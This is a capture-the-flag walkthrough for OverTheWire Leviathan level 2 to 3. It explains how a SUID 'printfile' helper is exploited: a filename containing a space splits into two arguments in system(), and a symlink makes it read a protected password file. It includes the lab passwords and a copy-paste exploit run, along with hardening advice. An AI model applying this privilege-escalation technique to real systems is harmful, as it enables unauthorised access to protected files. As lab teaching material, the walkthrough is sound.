---
title: "OverTheWire Leviathan — Level 2 → 3"
description: "A step by step tutorial for OverTheWire Leviathan Level 2 → 3."
pubDate: "2023-12-03"
slug: "overTheWire-Leviathan-Level-2-to-3"
category: "Linux"
series: "leviathan"
seriesOrder: 3
difficulty: "Beginner"
tags: ["overthewire", "linux", "priv-esc", "suid", "command-injection", "ltrace-strace", "ssh"]
officialUrl: "https://overthewire.org/wargames/leviathan/leviathan3.html"
comments: true
readingTime: 7
---

---

## Login

Log in as **leviathan2** using the password from Level 1 → 2.

```bash
ssh leviathan2@leviathan.labs.overthewire.org -p 2223
# password: NsN1HwFoyN
```

> Why? Each level is a different UNIX user. To solve 2 → 3 you must be `leviathan2`.

---

## Task

There is a **SUID binary** `printfile` in `leviathan2`’s home. Use it to obtain the password for **leviathan3**.

---

## A little bit of Theory

* **Real vs. effective UIDs under SUID:** When the Linux kernel executes a binary with the `S_ISUID` permission bit (`-r-sr-x---`), `execve(2)` preserves the caller's **real UID** (`ruid`, here `leviathan2`) and **real GID**, while setting the **effective UID** (`euid`) and **saved set-user-ID** (`suid`) to the file's owner (`leviathan3`). File permission checks during `open(2)` use `euid`, which is why a SUID binary can read files owned by `leviathan3`.
* **Why `access(2)` creates a logic gap:** Unlike `open(2)`, the `access(pathname, R_OK)` syscall checks permissions against the **real UID** (`ruid`) rather than `euid`. Developers historically used it to ask "could the unprivileged caller read this path on their own?" before operating on it—but checking a path string first and opening it later (especially across a shell invocation) introduces both a **TOCTOU** (Time-of-Check to Time-of-Use) race and a path-interpretation mismatch.
* **Why `setreuid()` appears before `system()`:** Standard `/bin/sh` (such as `dash` on Debian/Ubuntu) drops elevated privileges by resetting `euid = ruid` at startup whenever `ruid != euid`. Programs that intentionally run a subcommand with elevated privileges call `setreuid(geteuid(), geteuid())` first so both IDs match.
* **The `ptrace` caveat with `ltrace`:** When you attach `ltrace` or `gdb` to a SUID binary as an unprivileged user, the kernel disables SUID privilege elevation (`AT_SECURE` / non-dumpable behavior) so you cannot tamper with a higher-privileged process's memory. That is why `ltrace` shows `setreuid(12002, 12002)` (`leviathan2`) instead of `leviathan3`, while running `./printfile` normally elevates to `leviathan3`.
* **Shell word splitting + symlinks:** `system(3)` does not execute `/bin/cat` directly—it invokes `/bin/sh -c "<command>"`. If a binary formats an unquoted path with `snprintf("/bin/cat %s", argv[1])`, any space inside `argv[1]` causes `/bin/sh` to split one filename into two separate `argv` tokens for `cat`. A symlink pointing at `/etc/leviathan_pass/leviathan3` under the first token's name lets `cat` dereference the secret file while `access()` only ever validated the harmless spaced file.

```
./printfile "/tmp/xxx/test file.txt"
   │
   ├─► 1. access("/tmp/xxx/test file.txt", R_OK)
   │        └─ checked as ruid (leviathan2) → 0 (allowed)
   │
   ├─► 2. snprintf(buf, 511, "/bin/cat %s", argv[1])
   │        └─ "/bin/cat /tmp/xxx/test file.txt"
   │
   └─► 3. setreuid(...) + system(buf) → /bin/sh -c ...
            └─ shell splits on space into 2 args:
               argv[1] = "/tmp/xxx/test"  ──(symlink)──► /etc/leviathan_pass/leviathan3
               argv[2] = "file.txt"       ──► ignored error on stderr
```

**Further reading:**

* <a href="https://man7.org/linux/man-pages/man2/access.2.html" target="_blank" rel="noopener">`access(2)` — real-UID permission check</a>
* <a href="https://man7.org/linux/man-pages/man2/setreuid.2.html" target="_blank" rel="noopener">`setreuid(2)`</a>
* <a href="https://man7.org/linux/man-pages/man3/system.3.html" target="_blank" rel="noopener">`system(3)` — shell execution semantics</a>
* <a href="https://man7.org/linux/man-pages/man1/ln.1.html" target="_blank" rel="noopener">`ln` (symlinks)</a>
* <a href="https://man7.org/linux/man-pages/man1/ltrace.1.html" target="_blank" rel="noopener">`ltrace`</a>

---

## Solution

1. **Spot the SUID binary**

   ```bash
   ls -la
   ```

   Expected:

   ```
   -r-sr-x--- 1 leviathan3 leviathan2 7436 Aug 26  2019 printfile
   ```

   *Why?* We need a binary that runs as **leviathan3**.

   ![inspect](/assets/images/leviathan/level-2-to-3/inspect.jpg)

2. **Try the program**

   ```bash
   ./printfile
   # then
   ./printfile .bash_logout
   # and
   ./printfile /etc/leviathan_pass/leviathan3
   ```

   Typical:

   ```
   *** File Printer ***
   Usage: ./printfile filename
   ```

   For a readable file you own:

   ```
   ./printfile .bash_logout
   # ~/.bash_logout: executed by bash(1) when login shell exits.
   ...
   ```

   Output:

   ```
   You cant have that file...
   ```

   *Why?* It prints readable files, but refuses the password file (“You cant have that file...”).

   ![usage/ok](/assets/images/leviathan/level-2-to-3/usage.jpg)
   ![print](/assets/images/leviathan/level-2-to-3/print.jpg)

3. **Trace to understand the checks**

   ```bash
   ltrace ./printfile .bash_logout
   ```
   
   Snippet (typical):

   ```
   access(".bash_logout", 4)                         = 0
   snprintf("/bin/cat .bash_logout", 511, "/bin/cat %s", ".bash_logout") = 21
   setreuid(12002, 12002)                            = 0
   system("/bin/cat .bash_logout")                   = 0
   ```

   *Why?* We see the order:
   `access(filename, R_OK)` **as leviathan2**, then later `setreuid(leviathan3)` and `system("/bin/cat %s")`.
   So the permission check happens **before** it becomes `leviathan3`, and then a shell command is built with **`%s`**.

   ![ltrace-ok](/assets/images/leviathan/level-2-to-3/ltrace-ok.jpg)

4. **Probe with a filename that contains a space**

   ```bash
   dir=$(mktemp -d)
   touch "$dir/test file.txt"
   ltrace ./printfile "$dir/test file.txt"
   ```

   Trace shows:

   ```
   access("/tmp/.../test file.txt", 4) = 0
   system("/bin/cat /tmp/.../test file.txt")
   # cat treats these as TWO args: '/tmp/.../test' and 'file.txt'
   ```

   *Why?* `access()` sees the full path (allowed), but `/bin/cat %s` is tokenized by the shell: the first token is `…/test` and the second is `file.txt`. That split is our injection point.

   ![ltrace-space](/assets/images/leviathan/level-2-to-3/ltrace-space.jpg)

5. **Exploit via a symlink named `test`**

   ```bash
   ln -s /etc/leviathan_pass/leviathan3 "$dir/test"
   chmod 777 "$dir"
   ls -la "$dir"
   ```

   *Why?* When `/bin/cat` receives the split tokens, it will read `"$dir/test"` first — our **symlink** that points at the real password file. Setting `chmod 777 "$dir"` (or at minimum `711` / `755` so `leviathan3` has traverse `x` permission) is required because `mktemp -d` creates directories with restrictive `0700` permissions by default.

   ![symlink](/assets/images/leviathan/level-2-to-3/symlink.jpg)

6. **Trigger the read and capture the password**

   ```bash
   ./printfile "$dir/test file.txt"
   ```

   *Why?* `/bin/cat` follows the first token `"$dir/test"` → dereferences to `/etc/leviathan_pass/leviathan3` and prints the password. It will also complain about `file.txt`, which we can ignore.

   ![decrypt](/assets/images/leviathan/level-2-to-3/decrypt.jpg)

---

## Password

```
f0n8h2iWLP
```

---

## Companion inspection: verifying without `ltrace`

If `ltrace` is unavailable or you want a second angle on how `printfile` handles arguments, static and syscall-level tools confirm the same bug quickly:

* **`strings ./printfile` or `objdump -d -M intel ./printfile`:** Scanning `.rodata` immediately reveals the hardcoded `"/bin/cat %s"` format string next to calls to `access@plt`, `snprintf@plt`, `setreuid@plt`, and `system@plt`. Seeing `"/bin/cat %s"` alongside `system` is a classic red flag before running a single test input.
* **`strace -f -e trace=file,process ./printfile "$dir/test file.txt"`:** Following forked children (`-f`) shows `/bin/sh` spawning `execve("/bin/cat", ["/bin/cat", "/tmp/.../test", "file.txt"], ...)`—making the shell's two-argument split directly visible in the kernel `execve` array. (Like `ltrace`, `strace` runs without SUID elevation, so test against a dummy `test` file when inspecting the `execve` call.)

---

## Hardening note: stopping shell splitting and TOCTOU

This level packs two classic C/UNIX vulnerabilities into one ~50-line helper: **shell command injection via unquoted `system()`** and **path-based TOCTOU** around `access()`.

1. **Never pass user paths through `system()` or `popen()`:** Even quoting with `'%s'` fails if the path itself contains single quotes or shell metacharacters. Instead, spawn binaries directly with `execve()` / `execv()` and an explicit argument vector (`char *args[] = {"/bin/cat", "--", path, NULL};`), which bypasses `/bin/sh` completely and guarantees spaces cannot split arguments. Better yet, read the file in C with `open()` + `read()` and avoid spawning `cat` at all.
2. **Validate the open file descriptor, not the path string:** Checking `access(path, R_OK)` and later opening `path` leaves a window where a symlink can change or where two components resolve differently. A safer pattern opens the file **before** elevating privileges (or after permanently dropping privileges via `seteuid(getuid())`), uses `O_NOFOLLOW` if symlinks should be rejected, and verifies `fstat()` on the resulting file descriptor (`fd`) rather than re-resolving the path.
3. **Kernel & compiler context:** Modern Linux distros enable `fs.protected_symlinks=1` by default, blocking symlinks in sticky world-writable directories like `/tmp` when the symlink owner differs from the directory owner. Here, creating our own `mktemp -d` subdirectory bypasses that sticky-dir check because `leviathan2` owns both the directory and the symlink—proving why kernel sysctls cannot rescue unsafe `access()` + `system()` logic in application code.

---

## Troubleshooting

* **“You cant have that file…” immediately?** Ensure you’re calling the **spaced** name: `"$dir/test file.txt"`.
* **No output, only errors for `file.txt`?** Re-create the symlink: `ln -sf /etc/leviathan_pass/leviathan3 "$dir/test"`.
* **Permission denied on temp dir?** `chmod 777 "$dir"` (or `chmod 755 "$dir"`) so the SUID owner (`leviathan3`) has traverse (`+x`) permission to enter your temp directory.
* **Why did `ltrace` show `12002` instead of `12003`?** That is expected: Linux disables SUID elevation under `ptrace`, so `geteuid()` returns your own UID (`leviathan2`) during tracing.
* **Different tmp path names?** That’s fine; `mktemp -d` generates random names each time.

---

## Copy-paste quick run

```bash
ssh leviathan2@leviathan.labs.overthewire.org -p 2223
# password: NsN1HwFoyN

cd ~
ls -la                         # see SUID ./printfile
ltrace ./printfile .bash_logout

dir=$(mktemp -d)
touch "$dir/test file.txt"
ln -s /etc/leviathan_pass/leviathan3 "$dir/test"
chmod 777 "$dir"
./printfile "$dir/test file.txt"   # → f0n8h2iWLP
```

---

**Congrats 🎉** You abused **argument splitting** + **symlinks** to make a SUID helper read a protected file. On to **leviathan3**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)

